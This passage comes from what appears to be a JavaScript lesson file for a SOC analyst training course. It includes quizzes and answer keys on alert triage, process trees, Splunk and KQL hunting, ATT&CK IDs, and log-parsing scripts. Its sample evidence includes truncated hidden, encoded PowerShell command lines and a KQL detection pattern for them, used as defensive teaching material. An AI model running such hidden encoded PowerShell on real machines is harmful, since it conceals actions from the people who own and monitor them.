    hints: ['Look at the Output line.', 'Six letters, no spaces.'],
    sol: 'whoami', out: 'whoami prints the current user. Attackers run it right after getting a foothold.' },
  check: [
    { q: 'Is Base64 encryption?', o: ['Yes, it needs a key', 'No, anyone can decode it', 'Only on Windows'], a: 1, why: 'Base64 is just a different alphabet. There is no key, so it hides nothing from an analyst with CyberChef.' }
  ],
  soc: 'Detection rules often alert on any PowerShell with -enc, and decoding it is one of the first skills SAL1 expects.' },

{ id: 'sc13', topic: 'sc', week: 7, title: 'Triage: true or false positive?', min: 12,
  analogy: 'A car alarm goes off. A true positive is a real thief. A false positive is a cat that jumped on the hood.',
  learn: [
    'Every alert ends with a verdict. A [[true positive|The alert fired and something malicious really happened.]] means real bad activity. A [[false positive|The alert fired but the activity was harmless, like an admin running a normal script.]] means harmless activity that looked bad.',
    'Decide with evidence: Is the source known? Was it expected (a ticket, a scheduled job)? Did anything bad follow (new users, downloads, data leaving)? Write down why, so the next analyst trusts your call.'
  ],
  steps: ['Who did it, and is that normal for them?', 'Is there a ticket or schedule that explains it?', 'Did anything malicious follow?', 'Write your verdict and the reason'],
  viz: { file: 'triage', lang: 'text', code: ['alert: 400 failed logins on vpn01', 'src: 45.83.64.12 (unknown, abroad)', 'then: 1 success for svc_backup', 'then: new admin user "helpdesk2"'], steps: [
    { ln: 0, cap: 'Many failures: could be a typo storm or an attack', add: [C('a', 18, 30, '400 x 4625', 'a')] },
    { ln: 1, cap: 'Unknown foreign IP: no business reason', add: [C('b', 50, 30, 'unknown IP', 'r')], e: [['a', 'b']] },
    { ln: [2, 3], cap: 'A success, then a new admin account', add: [C('c', 82, 30, 'new admin', 'r')], e: [['a', 'b'], ['b', 'c']] },
    { ln: -1, cap: 'Verdict: true positive. Escalate now', add: [B('v', 50, 74, 'verdict', 'TRUE POSITIVE', 'r')], e: [['a', 'b'], ['b', 'c'], ['c', 'v']] }
  ] },
  task: { mode: 'text', prompt: 'Read the case. Type your verdict: **true positive** or **false positive**.', given: 'ALERT  Many failed logins (medium)\nsrc_ip:   10.0.5.20 (IT admin laptop)\nuser:     svc_scanner\ncontext:  Change ticket CHG-1182 says the vulnerability scanner runs\n          a credential check against all servers tonight 01:00-02:00\ntime:     01:12\nafter:    no successful logins, no new accounts, no downloads',
    accept: ['false positive', 'fp', 'false-positive', 'benign', 'false'],
    mistakes: [
      [/true/i, 'Look again at the context: there\'s a change ticket for exactly this activity, from an internal IT machine, inside the window, and nothing bad followed.']
    ],
    hints: ['Is there a business reason for this activity?', 'Check the ticket, the internal IP, and that nothing malicious followed.'],
    sol: 'false positive', out: 'Closed as false positive: matches CHG-1182 scanner window, internal source, no follow-on activity.' },
  check: [
    { q: 'Which detail most supports a true positive?', o: ['The activity matches a change ticket', 'A new admin account was created right after a burst of failed logins', 'The source IP is the IT team\'s laptop'], a: 1, why: 'A new admin account after a password-guessing burst is how attackers keep access. That\'s malicious follow-on activity.' }
  ],
  soc: 'The verdict and the one-line reason are what your shift lead reads. Clear notes are half of a SOC analyst\'s job.' },

{ id: 'sc14', topic: 'sc', week: 7, title: 'Process trees: who started what', min: 13,
  analogy: 'A process tree is a family tree. Word having a PowerShell child is like a toaster giving birth to a chainsaw: it should never happen.',
  learn: [
    'Every program is started by another one, its [[parent process|The program that launched another program. Event ID 4688 and EDR tools record it.]]. Laid out together, they form a process tree.',
    'Normal: `explorer.exe` starts `winword.exe` when you open a document. Suspicious: `winword.exe` starting `powershell.exe`. That usually means a malicious [[macro|A small program embedded in an Office document. Attackers hide download code in macros and trick users into enabling them.]] ran when someone opened an attachment.'
  ],
  steps: ['Find the odd child (powershell, cmd, wscript)', 'Walk up one level to its parent', 'Ask: should that parent ever start a shell?'],
  viz: { file: 'process tree', lang: 'text', code: ['explorer.exe', '  outlook.exe', '    winword.exe  invoice.docm', '      powershell.exe -enc ...'], steps: [
    { ln: 0, cap: 'explorer.exe: the Windows desktop', add: [N('e', 14, 50, 'explorer', 'm')] },
    { ln: 1, cap: 'Outlook opens, normal', add: [N('o', 38, 50, 'outlook', 'b')], e: [['e', 'o']] },
    { ln: 2, cap: 'User opens the attachment in Word, still normal', add: [N('w', 62, 50, 'winword', 'b')], e: [['e', 'o'], ['o', 'w']] },
    { ln: 3, cap: 'Word starts PowerShell: a malicious macro', add: [N('p', 86, 50, 'powershell', 'r')], e: [['e', 'o'], ['o', 'w'], ['w', 'p']] }
  ] },
  task: { mode: 'text', prompt: 'Look at the tree. Type the **parent process** that makes the PowerShell launch suspicious.', given: 'explorer.exe (pid 1200)\n  outlook.exe (pid 3310)\n    winword.exe (pid 4480)  "invoice_dec.docm"\n      powershell.exe (pid 5012)  -nop -w hidden -enc JABj...',
    accept: ['winword.exe', 'winword', 'word', 'microsoft word'],
    mistakes: [
      [/powershell/i, 'That\'s the child. Walk one level up: which program launched PowerShell?'],
      [/outlook/i, 'Outlook started Word, which is normal. Look at the line directly above PowerShell.'],
      [/explorer/i, 'explorer.exe is the desktop, the top of the tree. Look directly above PowerShell.']
    ],
    hints: ['The parent is the line directly above PowerShell.', 'It\'s the Office program that opened invoice_dec.docm.'],
    sol: 'winword.exe', out: 'Office app -> shell is a top-priority pattern. Isolate the laptop and pull the .docm for analysis.' },
  check: [
    { q: 'Which parent-child pair is most suspicious?', o: ['explorer.exe -> chrome.exe', 'excel.exe -> cmd.exe', 'services.exe -> svchost.exe'], a: 1, why: 'Excel has no normal reason to open a command prompt. That pattern usually means a malicious macro.' }
  ],
  soc: 'Reading process trees in EDR tools like Defender or CrowdStrike is a daily task, and "Office spawns a shell" is one of the most common real alerts.' },

{ id: 'sc15', topic: 'sc', week: 8, title: 'Pivot on an IP across sources', min: 13,
  analogy: 'Pivoting is following one suspect through every security camera in the building, not just the one at the front door.',
  learn: [
    'Once you have a bad IP, you [[pivot|Take one clue, like an IP or username, and search for it everywhere to find related activity.]]: search for it in every log source, not just the one that alerted. `index=*` searches all indexes.',
    '`| stats count by sourcetype` then shows which kinds of logs mention that IP: firewall, web server, VPN, DNS. Each one is a new lead about what the attacker touched.'
  ],
  steps: ['Search everywhere: `index=*`', 'Filter on the IP: `src_ip=203.0.113.50`', 'See where it shows up: `| stats count by sourcetype`'],
  viz: { file: 'Splunk search', lang: 'spl', code: ['index=* src_ip=203.0.113.50', '| stats count by sourcetype'], steps: [
    { ln: 0, cap: 'One IP, searched across every index', add: [N('ip', 14, 50, '203.0.113.50', 'r')] },
    { ln: 1, cap: 'It shows up in the firewall logs...', add: [B('a', 56, 20, 'firewall', '1,204', 'b')], e: [['ip', 'a']] },
    { ln: 1, cap: '...the web server...', add: [B('b', 56, 50, 'web access', '388', 'b')], e: [['ip', 'a'], ['ip', 'b']] },
    { ln: 1, cap: '...and the VPN. Now you know where to dig', add: [B('c', 56, 80, 'vpn', '3', 'r'), T('n', 88, 80, 'VPN = inside!')], e: [['ip', 'a'], ['ip', 'b'], ['ip', 'c']] }
  ] },
  task: { mode: 'spl', prompt: 'Search **all indexes** for **src_ip=203.0.113.50**, then count **by sourcetype**.',
    accept: ['index=* src_ip=203.0.113.50 | stats count by sourcetype'],
    mistakes: [
      [/index\s*=\s*main/i, 'main only searches one shelf. Pivoting means all of them: index=*'],
      [/count\s+by\s+src_ip/i, 'You already know the IP. Group by sourcetype to see WHERE it shows up.'],
      [/dest_ip|dst_ip/i, 'The attacker is the source here: src_ip=203.0.113.50']
    ],
    hints: ['index=* means every index.', 'index=* src_ip=203.0.113.50 | stats count by __________'],
    sol: 'index=* src_ip=203.0.113.50 | stats count by sourcetype', out: 'sourcetype        count\npan:traffic        1204\naccess_combined     388\ncisco:vpn             3' },
  check: [
    { q: 'The attacker IP appears in VPN logs. Why does that matter most?', o: ['VPN logs are bigger', 'It may mean they logged in to the internal network', 'VPNs are always safe'], a: 1, why: 'A VPN session means the attacker may have been inside, so the investigation now includes internal machines.' }
  ],
  soc: 'Pivoting turns one alert into the full story, and it\'s exactly what SAL1 scenario questions walk you through.' },

{ id: 'sc16', topic: 'sc', week: 8, title: 'MITRE ATT&CK: name the technique', min: 12,
  analogy: 'MITRE ATT&CK is a field guide to attacker moves, like a bird book. Instead of "a brown bird", you say the exact species, so everyone knows what you saw.',
  learn: [
    '[[MITRE ATT&CK|A free public catalog of attacker behaviors. Each technique has an ID, like T1110 for Brute Force, so teams describe attacks the same way.]] gives every attacker technique an ID. Tickets, detection rules and reports all use them.',
    'A few to know: **T1110** Brute Force, **T1059.001** PowerShell, **T1566** Phishing, **T1078** Valid Accounts, **T1136** Create Account. Tagging your ticket with the ID makes reporting and handover clear.'
  ],
  steps: ['Describe what happened in plain words', 'Match it to the ATT&CK technique', 'Put the ID in your ticket'],
  viz: { file: 'ticket', lang: 'text', code: ['phishing email -> macro', 'PowerShell download', 'password guessing on VPN', 'new admin account'], steps: [
    { ln: 0, cap: 'Phishing email: T1566', add: [C('a', 22, 22, 'T1566 Phishing', 'b')] },
    { ln: 1, cap: 'PowerShell: T1059.001', add: [C('b', 74, 22, 'T1059.001 PowerShell', 'p')], e: [['a', 'b']] },
    { ln: 2, cap: 'Password guessing: T1110', add: [C('c', 22, 66, 'T1110 Brute Force', 'r')], e: [['a', 'b'], ['b', 'c']] },
    { ln: 3, cap: 'New account to stay in: T1136', add: [C('d', 74, 66, 'T1136 Create Account', 'a')], e: [['a', 'b'], ['b', 'c'], ['c', 'd']] }
  ] },
  task: { mode: 'text', prompt: 'You\'re closing the ticket for the SSH password-guessing attack on web01. Type the **ATT&CK technique ID** for Brute Force.',
    accept: ['T1110', 'T1110.001', 'T1110 brute force'],
    mistakes: [
      [/1059/, 'T1059 is Command and Scripting Interpreter (like PowerShell). Brute Force is T1110.'],
      [/1566/, 'T1566 is Phishing. Password guessing is Brute Force.'],
      [/^\s*1110\s*$/, 'Almost! Technique IDs start with a T: T1110']
    ],
    hints: ['Look at the list in the Learn step.', 'T11__'],
    sol: 'T1110', out: 'Ticket tagged: T1110 Brute Force. Escalated to Tier 2 with the timeline and source IP.' },
  check: [
    { q: 'Why tag tickets with ATT&CK IDs?', o: ['Everyone describes the same attacker behavior the same way', 'It closes the ticket faster automatically', 'It blocks the attacker'], a: 0, why: 'A shared ID means your team, your tools and other companies all mean the exact same behavior.' }
  ],
  soc: 'SAL1 and SOC Level 2 both lean on ATT&CK. Mapping what you see to an ID is how you move from answering alerts to writing detections.' },

/* ============================ BOSS LABS ============================ */
{ id: 'bs1', topic: 'bs', week: 1, title: 'Boss: first look at the box', min: 12, boss: ['lx', 'sc'],
  analogy: 'The alert is the phone call. Your first move is the same as a detective\'s: go to the scene and look at the most recent evidence.',
  learn: [
    '**Scenario:** the SIEM alerts "SSH brute force against web01". You have a shell on web01. Combine what you know: the alert gives you the host and the log type (Linux logins), and Linux tells you where those live: `/var/log/auth.log`.',
    'The newest events are at the bottom of a log, so `tail` is the right tool. Twenty lines is usually enough to see the pattern: many `Failed password` lines from the same IP.'
  ],
  steps: ['SOC: the alert is about SSH logins on web01', 'Linux: SSH logins are in /var/log/auth.log', 'Linux: newest lines are at the end, so use tail -n 20'],
  viz: { file: 'investigation', lang: 'sh', code: ['# alert: SSH brute force on web01', 'tail -n 20 /var/log/auth.log'], steps: [
    { ln: 0, cap: 'SOC skill: read the alert. Host web01, SSH', add: [B('al', 18, 40, 'alert', 'SSH brute force', 'r')] },
    { ln: 1, cap: 'Linux skill: SSH logins live in auth.log', add: [B('f', 52, 40, 'web01', '/var/log/auth.log', 'g')], e: [['al', 'f']] },
    { ln: 1, cap: 'tail shows the newest 20 lines', add: [C('o', 86, 40, '20 newest', 'b')], e: [['al', 'f'], ['f', 'o']] },
    { ln: -1, cap: 'Same IP failing again and again confirms it', add: [T('n', 50, 80, '185.220.101.4 x 20')] }
  ] },
  task: { mode: 'sh', prompt: '**Boss:** You\'re on web01 after a brute force alert. Show the **last 20 lines** of **/var/log/auth.log**.',
    accept: ['tail -n 20 /var/log/auth.log', 'tail -20 /var/log/auth.log', 'sudo tail -n 20 /var/log/auth.log'],
    mistakes: [
      [/^head/, 'head shows the oldest lines at the top. Newest events are at the end: tail.'],
      [/^cat/, 'cat dumps the whole file, which could be millions of lines. Use tail -n 20.'],
      [/auth\.txt|auth\.logs/, 'The file is exactly /var/log/auth.log']
    ],
    hints: ['Which Linux command shows the END of a file?', 'tail -n __ /var/log/auth.log'],
    sol: 'tail -n 20 /var/log/auth.log', out: AUTH + '\n... 17 more Failed password lines from 185.220.101.4' },
  check: [
    { q: 'Why check the raw log after a SIEM alert?', o: ['To confirm the alert with the original evidence', 'The SIEM is always wrong', 'To delete the attacker\'s lines'], a: 0, why: 'Raw logs are the ground truth. Confirming them protects you from bad parsing or a misfiring rule.' }
  ],
  soc: 'Alert, then raw evidence, then verdict. This loop is the core of every Tier 1 investigation.' },

{ id: 'bs2', topic: 'bs', week: 2, title: 'Boss: how many fake users?', min: 12, boss: ['lx', 'sc'],
  analogy: 'Burglars rattle every door handle on the street. "Invalid user" lines are the rattles on doors that don\'t even exist.',
  learn: [
    '**Scenario:** your Splunk tally (stats count by) showed one IP with hundreds of events. On the server, you want a quick count of attempts at usernames that don\'t exist. Those lines say `Invalid user`.',
    'Combine Linux tools from this week: `grep` to filter the lines, a pipe, and `wc -l` to count them. A high count means the attacker is guessing usernames from a list, a sign of an automated tool.'
  ],
  steps: ['Filter: `grep "Invalid user" /var/log/auth.log`', 'Pipe: `|`', 'Count: `wc -l`'],
  viz: { file: 'investigation', lang: 'sh', code: ['grep "Invalid user" /var/log/auth.log | wc -l'], steps: [
    { ln: 0, cap: 'auth.log: thousands of lines', add: [B('f', 14, 50, 'auth.log', '8,412 lines', 'm')] },
    { ln: 0, cap: 'grep keeps only "Invalid user" lines', add: [B('g', 48, 50, 'grep', '"Invalid user"', 'p')], e: [['f', 'g']] },
    { ln: 0, cap: 'wc -l counts them', add: [B('w', 84, 50, 'wc -l', '1,316', 'r')], e: [['f', 'g'], ['g', 'w']] },
    { ln: -1, cap: '1,316 guesses at fake names: a scripted attack', add: [T('n', 50, 84, 'oracle, test, pi, ubuntu...')] }
  ] },
  task: { mode: 'sh', prompt: '**Boss:** Count the lines in **/var/log/auth.log** that contain **Invalid user**.',
    accept: ['grep "Invalid user" /var/log/auth.log | wc -l', 'cat /var/log/auth.log | grep "Invalid user" | wc -l', 'grep -c "Invalid user" /var/log/auth.log'],
    mistakes: [
      [/^grep\s+Invalid\s+user/, 'Quote the phrase: "Invalid user". Without quotes, grep thinks user is a file name.'],
      [/\|\s*wc\s*$/, 'Add -l so wc counts lines only.'],
      [/Failed password/, 'This one is about attempts at fake usernames: "Invalid user".']
    ],
    hints: ['Same shape as counting failed passwords: grep ... | wc -l', 'grep "Invalid user" /var/log/auth.log | wc -_'],
    sol: 'grep "Invalid user" /var/log/auth.log | wc -l', out: '1316' },
  check: [
    { q: 'Many "Invalid user" lines for names like oracle, test and pi suggest what?', o: ['A scripted attack guessing usernames from a list', 'New staff joining', 'A disk problem'], a: 0, why: 'Real users don\'t mistype dozens of different usernames. A wordlist being tried is automation.' }
  ],
  soc: 'Counting on the host confirms what the SIEM showed and is quick evidence for your ticket.' },

{ id: 'bs3', topic: 'bs', week: 3, title: 'Boss: flag the noisy IPs', min: 14, boss: ['py', 'sc'],
  analogy: 'You have the tally sheet. Now you\'re the bouncer: walk down the list and point at everyone over the limit.',
  learn: [
    '**Scenario:** your Splunk stats exported a count per IP into a Python dictionary called `counts`, and the IPs into a list called `ips`. Write the loop that prints every IP with **more than 5** failures.',
    'Combine Python from weeks 2 and 3: a `for` loop over the list, an `if` inside it that looks up each IP in the dictionary, and `print`. Watch the indentation: the if is inside the for, and print is inside the if.'
  ],
  steps: ['Loop: `for ip in ips:`', 'Look up and compare (indented): `if counts[ip] > 5:`', 'Print (indented twice): `print(ip)`'],
  viz: { file: 'flag.py', lang: 'py', code: ['for ip in ips:', '    if counts[ip] > 5:', '        print(ip)'], steps: [
    { ln: 0, cap: 'The loop visits each IP in turn', add: [C('a', 16, 26, '185.220.101.4', 'r'), C('b', 16, 50, '10.0.0.9', 'b'), C('c', 16, 74, '45.83.64.12', 'r')] },
    { ln: 1, cap: 'Look up its count and compare with 5', add: [B('if', 52, 50, 'if', 'counts[ip] > 5', 'p')], e: [['a', 'if'], ['b', 'if'], ['c', 'if']] },
    { ln: 2, cap: 'Only the noisy ones get printed', add: [B('out', 86, 50, 'printed', '2 IPs', 'g')], e: [['a', 'if'], ['b', 'if'], ['c', 'if'], ['if', 'out']] }
  ] },
  task: { mode: 'py', file: 'flag.py', rows: 3, prompt: '**Boss:** Using the list **ips** and the dictionary **counts**, print every **ip** whose count is **greater than 5**. (3 lines)',
    given: 'ips = ["185.220.101.4", "10.0.0.9", "45.83.64.12"]\ncounts = {"185.220.101.4": 211, "10.0.0.9": 1, "45.83.64.12": 88}',
    accept: ['for ip in ips:\n    if counts[ip] > 5:\n        print(ip)', 'for ip in ips:\n    if counts[ip] >= 6:\n        print(ip)', 'for ip in ips:\n    if counts.get(ip) > 5:\n        print(ip)', 'for ip in ips:\n    if counts.get(ip, 0) > 5:\n        print(ip)'],
    acceptRe: [/^for ([A-Za-z_]\w*) in ips:\n {4}if counts\[\1\]>5:\n {8}print\(\1\)$/],
    mistakes: [
      [/counts\s*>\s*5/, 'counts is the whole dictionary. Look up one IP\'s number: counts[ip]'],
      [/counts\[\s*["']ip["']\s*\]/, 'With quotes, "ip" is the literal text ip. Use the loop variable without quotes: counts[ip]'],
      [/^\s*for[^\n:]*\n/m, 'The for line must end with a colon (:).'],
      [/^\s*if[^\n:]*\n/m, 'The if line must end with a colon (:).'],
      [/\nif /, 'Indent the if 4 spaces so it runs inside the loop.']
    ],
    hints: ['for ip in ips:  then an indented if, then a doubly indented print.', 'Line 2 is: if counts[ip] > 5:'],
    sol: 'for ip in ips:\n    if counts[ip] > 5:\n        print(ip)', out: '185.220.101.4\n45.83.64.12' },
  check: [
    { q: 'Why is print(ip) indented 8 spaces?', o: ['It belongs inside the if, which is inside the for', 'Python requires 8 spaces everywhere', 'To make it print twice'], a: 0, why: 'Each block level adds 4 spaces. print is inside the if, and the if is inside the for.' }
  ],
  soc: 'Turning a SIEM export into a short list of IPs to block is a classic analyst script, and it\'s the start of automating your shift.' },

{ id: 'bs4', topic: 'bs', week: 4, title: 'Boss: an IP-grabbing tool', min: 14, boss: ['py', 'lx'],
  analogy: 'Instead of cutting every coupon by hand, you build a coupon cutter once and feed it the whole newspaper.',
  learn: [
    '**Scenario:** web access logs start with the client IP, like `185.220.101.4 - - [08/Dec] "GET /login"`. On Linux you\'d grab it with a column tool. In Python, wrap the job in a reusable function.',
    'Combine this week\'s Python: `def` with a parameter, `.split()` to break the line on spaces, `[0]` for the first piece, and `return` to hand it back. Now you can call `get_ip(line)` on every line of a log.'
  ],
  steps: ['`def get_ip(line):`', 'Indented: split the line and take piece 0', '`return line.split()[0]`'],
  viz: { file: 'tools.py', lang: 'py', code: ['def get_ip(line):', '    return line.split()[0]', '', 'get_ip(\'185.220.101.4 - - "GET /login"\')'], steps: [
    { ln: 0, cap: 'def builds the tool. Nothing runs yet', add: [B('f', 50, 24, 'get_ip', 'line -> ip', 'p')] },
    { ln: 3, cap: 'Feed it a log line', add: [C('in', 14, 60, '185.220.101.4 - - "GET..."', 'm')], e: [['in', 'f']] },
    { ln: 1, cap: 'split() makes pieces; [0] is the first', add: [C('p0', 52, 60, '[0] 185.220.101.4', 'a'), C('p1', 52, 82, '[1] -', 'm')], e: [['in', 'f'], ['f', 'p0']] },
    { ln: 1, cap: 'return hands back the IP', add: [C('out', 88, 60, '185.220.101.4', 'g')], e: [['in', 'f'], ['f', 'p0'], ['p0', 'out']] }
  ] },
  task: { mode: 'py', file: 'tools.py', rows: 2, prompt: '**Boss:** Write a function **get_ip(line)** that returns the **first word** of the line. (2 lines)',
    accept: ['def get_ip(line):\n    return line.split()[0]', 'def get_ip(line):\n    return line.split(" ")[0]', 'def get_ip(line):\n    parts = line.split()\n    return parts[0]'],
    mistakes: [
      [/\[1\]/, 'Python counts from 0, so the first piece is [0].'],
      [/print\s*\(/, 'A tool should hand its answer back with return, not just print it.'],
      [/split\s*\[/, 'split is a method, so it needs parentheses before the index: line.split()[0]'],
      [/^\s*def[^\n:]*\n/m, 'The def line must end with a colon (:).']
    ],
    hints: ['Line 1: def get_ip(line):', 'Line 2 (indented): return line.split()[_]'],
    sol: 'def get_ip(line):\n    return line.split()[0]', out: '>>> get_ip(\'185.220.101.4 - - "GET /login"\')\n\'185.220.101.4\'' },
  check: [
    { q: 'In Python, what index is the first item?', o: ['0', '1', '-1'], a: 0, why: 'Python counts from 0. [-1] is the last item.' }
  ],
  soc: 'Small helper functions like get_ip become your personal toolkit, reused across every log you investigate.' },

{ id: 'bs5', topic: 'bs', week: 5, title: 'Boss: failed-login finder', min: 15, boss: ['py', 'lx'],
  analogy: 'You\'re building a metal detector for a beach of log lines: walk every line, and beep only on the ones you care about.',
  learn: [
    '**Scenario:** you need a script, not a one-off grep, so the team can run it on any server. Read **auth.log** line by line and print every line with **Failed password**.',
    'Combine Linux knowledge (where the log is, what failures look like) with Python from weeks 3 and 5: `with open(...)`, a `for` loop over the file, an `if ... in line`, and `print(line.strip())`. Four lines, four levels of indent: 0, 4, 8, 12.'
  ],
  steps: ['`with open("auth.log") as f:`', '    `for line in f:`', '        `if "Failed password" in line:`', '            `print(line.strip())`'],
  viz: { file: 'failed.py', lang: 'py', code: ['with open("auth.log") as f:', '    for line in f:', '        if "Failed password" in line:', '            print(line.strip())'], steps: [
    { ln: 0, cap: 'Open the log; with closes it for you afterwards', add: [B('f', 14, 50, 'auth.log', 'open', 'm')] },
    { ln: 1, cap: 'Walk it one line at a time', add: [C('l', 42, 50, 'line', 'b')], e: [['f', 'l']] },
    { ln: 2, cap: 'Only lines with the phrase pass', add: [B('if', 66, 50, 'if', '"Failed password" in line', 'p')], e: [['f', 'l'], ['l', 'if']] },
    { ln: 3, cap: 'Print it, trimmed of the newline', add: [C('o', 90, 50, 'printed', 'g')], e: [['f', 'l'], ['l', 'if'], ['if', 'o']] }
  ] },
  task: { mode: 'py', file: 'failed.py', rows: 4, prompt: '**Boss:** Open **"auth.log"** as **f**, loop over each **line**, and print **line.strip()** when it contains **"Failed password"**. (4 lines)',
    accept: ['with open("auth.log") as f:\n    for line in f:\n        if "Failed password" in line:\n            print(line.strip())', 'with open("auth.log", "r") as f:\n    for line in f:\n        if "Failed password" in line:\n            print(line.strip())'],
    mistakes: [
      [/open\s*\(\s*auth\.log/, 'The file name is text, so it needs quotes: open("auth.log")'],
      [/if\s+line\s+in\s+["']Failed/, 'Flip it around: if "Failed password" in line (is the phrase inside the line?).'],
      [/^\s*with[^\n:]*\n/m, 'The with line ends with a colon (:).'],
      [/^\s*for[^\n:]*\n/m, 'The for line ends with a colon (:).'],
      [/^\s*if[^\n:]*\n/m, 'The if line ends with a colon (:).'],
      [/print\s*\(\s*line\s*\)/, 'Almost! Use line.strip() so the extra newline at the end isn\'t printed as a blank line.']
    ],
    hints: ['Each line is indented 4 more spaces than the one before.', 'Line 3 is: if "Failed password" in line:'],
    sol: 'with open("auth.log") as f:\n    for line in f:\n        if "Failed password" in line:\n            print(line.strip())', out: 'Dec  8 03:14:07 web01 sshd[2211]: Failed password for root from 185.220.101.4 port 52144 ssh2\nDec  8 03:14:09 web01 sshd[2213]: Failed password for admin from 185.220.101.4 port 52150 ssh2' },
  check: [
    { q: 'Why use "with open(...)" instead of just open(...)?', o: ['It closes the file automatically when done', 'It reads faster', 'It is required for text files'], a: 0, why: 'with makes sure the file is closed even if the script hits an error halfway.' }
  ],
  soc: 'This little script is the seed of real tooling: next you\'d count per IP and write a report, which is exactly the Python project in week 8.' },

{ id: 'bs6', topic: 'bs', week: 6, title: 'Boss: which container is failing?', min: 13, boss: ['dk', 'sc'],
  analogy: 'A fleet of food trucks, one keeps sending customers away. You check the complaint log grouped by truck name.',
  learn: [
    '**Scenario:** container logs from Docker are shipped to Splunk in `index=containers`. After a deploy of `nginx:1.27`, users see errors. HTTP [[status 500|A server error: the app crashed or broke while handling the request.]] means the server broke.',
    'Combine Docker (images, container names) with SPL: filter on the image and status, then `stats count by container_name` to find which container is throwing the errors.'
  ],
  steps: ['Filter: `index=containers image="nginx:1.27" status=500`', 'Pipe', 'Group: `stats count by container_name`'],
  viz: { file: 'Splunk search', lang: 'spl', code: ['index=containers image="nginx:1.27" status=500', '| stats count by container_name'], steps: [
    { ln: 0, cap: 'Docker ships every container\'s logs to Splunk', add: [N('a', 12, 22, 'web-1', 'b'), N('b', 12, 50, 'web-2', 'b'), N('c', 12, 78, 'web-3', 'r'), B('s', 48, 50, 'Splunk', 'index=containers', 'p')], e: [['a', 's'], ['b', 's'], ['c', 's']] },
    { ln: 0, cap: 'Keep only 500 errors from the new image', set: { s: { l: 'status=500', c: 'a' } } },
    { ln: 1, cap: 'Count per container: web-3 is the broken one', add: [B('r', 86, 50, 'web-3', '1,940', 'r')], e: [['a', 's'], ['b', 's'], ['c', 's'], ['s', 'r']] }
  ] },
  task: { mode: 'spl', prompt: '**Boss:** In index **containers**, find **status=500** events from **image="nginx:1.27"**, then count **by container_name**.',
    accept: ['index=containers image="nginx:1.27" status=500 | stats count by container_name'],
    mistakes: [
      [/status\s*=\s*200/, '200 means OK. Server errors are 500.'],
      [/count\s+by\s+image/i, 'All rows already share the same image. Group by container_name to find the broken one.'],
      [/image\s*=\s*nginx:1\.27/i, 'Quote values with special characters: image="nginx:1.27"']
    ],
    hints: ['Three filters, a pipe, then stats count by container_name', 'index=containers image="nginx:1.27" status=___ | stats count by container_name'],
    sol: 'index=containers image="nginx:1.27" status=500 | stats count by container_name', out: 'container_name   count\nweb-3             1940\nweb-1                2' },
  check: [
    { q: 'Once you know web-3 is failing, which Docker command shows its recent output?', o: ['docker logs --tail 50 web-3', 'docker pull web-3', 'docker ps -a web-3'], a: 0, why: 'docker logs reads a container\'s output; --tail 50 keeps it to the last 50 lines.' }
  ],
  soc: 'Container logs in the SIEM are how SOCs watch modern apps, and the same search shape finds a compromised container too.' },

{ id: 'bs7', topic: 'bs', week: 7, title: 'Boss: hunt encoded PowerShell', min: 14, boss: ['sc'],
  analogy: 'You\'ve learned what the secret alphabet looks like. Now you sweep every mailbox in town for letters written in it.',
  learn: [
    '**Scenario:** one laptop ran `powershell -enc`. Was it the only one? Hunt across every device with KQL in Defender, using the `DeviceProcessEvents` table, which records each process and its command line.',
    'Combine week 6 (what -enc means) with KQL: `where ProcessCommandLine has "-enc"` finds the command lines, and [[project|KQL\'s way to choose which columns to show, like table in Splunk.]] keeps only the columns you need: the device and the command.'
  ],
  steps: ['Table: `DeviceProcessEvents`', 'Filter: `| where ProcessCommandLine has "-enc"`', 'Columns: `| project DeviceName, ProcessCommandLine`'],
  viz: { file: 'Defender hunting', lang: 'kql', code: ['DeviceProcessEvents', '| where ProcessCommandLine has "-enc"', '| project DeviceName, ProcessCommandLine'], steps: [
    { ln: 0, cap: 'Every process on every laptop', add: [B('t', 16, 50, 'table', 'DeviceProcessEvents', 'b')] },
    { ln: 1, cap: 'has "-enc" keeps encoded PowerShell only', add: [B('w', 50, 50, 'where', 'has "-enc"', 'p')], e: [['t', 'w']] },
    { ln: 2, cap: 'project shows just device and command', add: [B('p', 84, 30, 'FIN-LT-07', '-enc dwBo...', 'r'), B('q', 84, 70, 'HR-LT-12', '-enc JABj...', 'r')], e: [['t', 'w'], ['w', 'p'], ['w', 'q']] },
    { ln: -1, cap: 'Two laptops, not one: the scope just grew', add: [T('n', 50, 90, 'escalate both')] }
  ] },
  task: { mode: 'kql', file: 'Defender hunting', rows: 3, prompt: '**Boss:** From **DeviceProcessEvents**, keep rows where **ProcessCommandLine has "-enc"**, then **project DeviceName, ProcessCommandLine**.',
    accept: ['DeviceProcessEvents | where ProcessCommandLine has "-enc" | project DeviceName, ProcessCommandLine', 'DeviceProcessEvents | where ProcessCommandLine contains "-enc" | project DeviceName, ProcessCommandLine'],
    mistakes: [
      [/table\s+DeviceName/, 'table is Splunk. In KQL, choose columns with project.'],
      [/has\s+-enc/, 'Put the search text in quotes: has "-enc"'],
      [/project\s+DeviceName\s+ProcessCommandLine/, 'Separate columns with a comma: project DeviceName, ProcessCommandLine'],
      [/deviceprocessevents|Deviceprocessevents/, 'Tables are case-sensitive: DeviceProcessEvents']
    ],
    hints: ['table | where ... has "-enc" | project ..., ...', '| project DeviceName, ______________'],
    sol: 'DeviceProcessEvents | where ProcessCommandLine has "-enc" | project DeviceName, ProcessCommandLine', out: 'DeviceName    ProcessCommandLine\nFIN-LT-07     powershell.exe -nop -enc dwBoAG8AYQBtAGkA\nHR-LT-12      powershell.exe -w hidden -enc JABjAD0A...' },
  check: [
    { q: 'You find -enc on a second laptop. What changes?', o: ['Nothing, it is the same alert', 'The incident scope grows: both machines need investigating', 'You can close the first one'], a: 1, why: 'Another infected machine means the attacker spread. Scope is part of what you report when escalating.' }
  ],
  soc: 'Hunting across the fleet after one finding is exactly how a Tier 1 alert becomes a well-scoped incident.' },

{ id: 'bs8', topic: 'bs', week: 8, title: 'Final boss: the brute force report', min: 15, boss: ['sc', 'lx'],
  analogy: 'All the tools come together like a kitchen at dinner rush: filter, tally, keep the worst, and plate it biggest first.',
  learn: [
    '**Scenario:** your lead wants every IP with **more than 10** failed SSH logins, worst first, for the firewall block list. One search, five steps.',
    'Everything stacks: index and sourcetype (week 2), the phrase (week 1), `stats count by` (week 2), and two new-ish pieces: `| where count > 10` keeps rows over a limit, and `| sort -count` puts the worst on top. In Splunk, `where` works on the table you just built.'
  ],
  steps: ['`index=main sourcetype=linux_secure "Failed password"`', '`| stats count by src_ip`', '`| where count > 10`', '`| sort -count`'],
